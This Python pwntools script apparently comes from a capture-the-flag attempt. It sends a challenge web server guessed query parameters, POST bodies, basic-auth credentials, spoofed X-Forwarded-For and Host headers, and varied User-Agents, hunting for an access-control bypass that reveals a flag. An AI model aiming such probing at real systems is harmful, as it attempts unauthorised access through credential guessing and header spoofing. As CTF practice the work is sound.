#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test(data, desc):
    try:
        io = remote(HOST, PORT, level='error')
        io.send(data)
        response = io.recvall(timeout=2)
        io.close()
        if response and (b"200" in response or b"flag" in response.lower() or 
                         b"ctf" in response.lower() or b"success" in response.lower() or
                         len(response) > 500):
            print(f"[+] {desc}:")
            print(f"    {response[:300]}")
            return True
        return False
    except:
        return False

# Try various query parameters
params = ["?flag", "?tiny", "?pwn", "?ctf", "?key=flag", "?id=1", "?debug=true", 
          "?admin=true", "?secret=tiny", "?password=tiny", "?token=tiny"]
for param in params:
    if test(f"GET /{param} HTTP/1.1\r\nHost: test\r\n\r\n".encode(), f"GET /{param}"):
        print(f"[!] Found working param: {param}")

# Try POST with data
print("\nTrying POST with various payloads:")
payloads = [
    b"flag", b"tiny", b"pwn", b"ctf{}", b"DUCTF{}", 
    b"key=tiny", b"password=tiny", b"token=tiny",
    b'{"flag":true}', b'{"tiny":true}', b'{"admin":true}'
]
for payload in payloads:
    req = b"POST / HTTP/1.1\r\nHost: test\r\nContent-Length: " + str(len(payload)).encode() + b"\r\n\r\n" + payload
    if test(req, f"POST with {payload[:20]}"):
        print(f"[!] Found working payload: {payload}")

# Try custom headers
print("\nTrying custom headers:")
headers = [
    b"X-Flag: true", b"X-Tiny: true", b"X-PWN: true", b"X-CTF: true",
    b"X-Admin: true", b"X-Debug: true", b"X-Secret: tiny",
    b"Authorization: Basic dGlueTp0aW55",  # tiny:tiny base64
    b"X-Auth: tiny", b"Cookie: flag=1", b"Cookie: tiny=1",
    b"User-Agent: tiny", b"User-Agent: pwn", b"User-Agent: exploit"
]
for header in headers:
    req = b"GET / HTTP/1.1\r\nHost: test\r\n" + header + b"\r\n\r\n"
    if test(req, f"Header: {header[:30]}"):
        print(f"[!] Found working header: {header}")

# Try different User-Agents
print("\nTrying various User-Agents:")
user_agents = ["tiny", "Tiny", "TINY", "pwn", "exploit", "TinyHTTPd", 
               "Mozilla/5.0", "curl/7.0", "wget/1.0", "python-requests"]
for ua in user_agents:
    req = f"GET / HTTP/1.1\r\nHost: test\r\nUser-Agent: {ua}\r\n\r\n".encode()
    if test(req, f"User-Agent: {ua}"):
        print(f"[!] Found working User-Agent: {ua}")

# Try X-Forwarded headers
print("\nTrying X-Forwarded headers:")
forwarded = ["127.0.0.1", "localhost", "0.0.0.0", "admin", "tiny"]
for fwd in forwarded:
    req = f"GET / HTTP/1.1\r\nHost: test\r\nX-Forwarded-For: {fwd}\r\n\r\n".encode()
    if test(req, f"X-Forwarded-For: {fwd}"):
        print(f"[!] Found working X-Forwarded-For: {fwd}")

# Try accessing with different Host values
print("\nTrying different Host values:")
hosts = ["localhost", "127.0.0.1", "tiny", "0.0.0.0", "admin", "flag"]
for host in hosts:
    req = f"GET / HTTP/1.1\r\nHost: {host}\r\n\r\n".encode()
    if test(req, f"Host: {host}"):
        print(f"[!] Found working Host: {host}")

print("\nNo interesting responses found.")
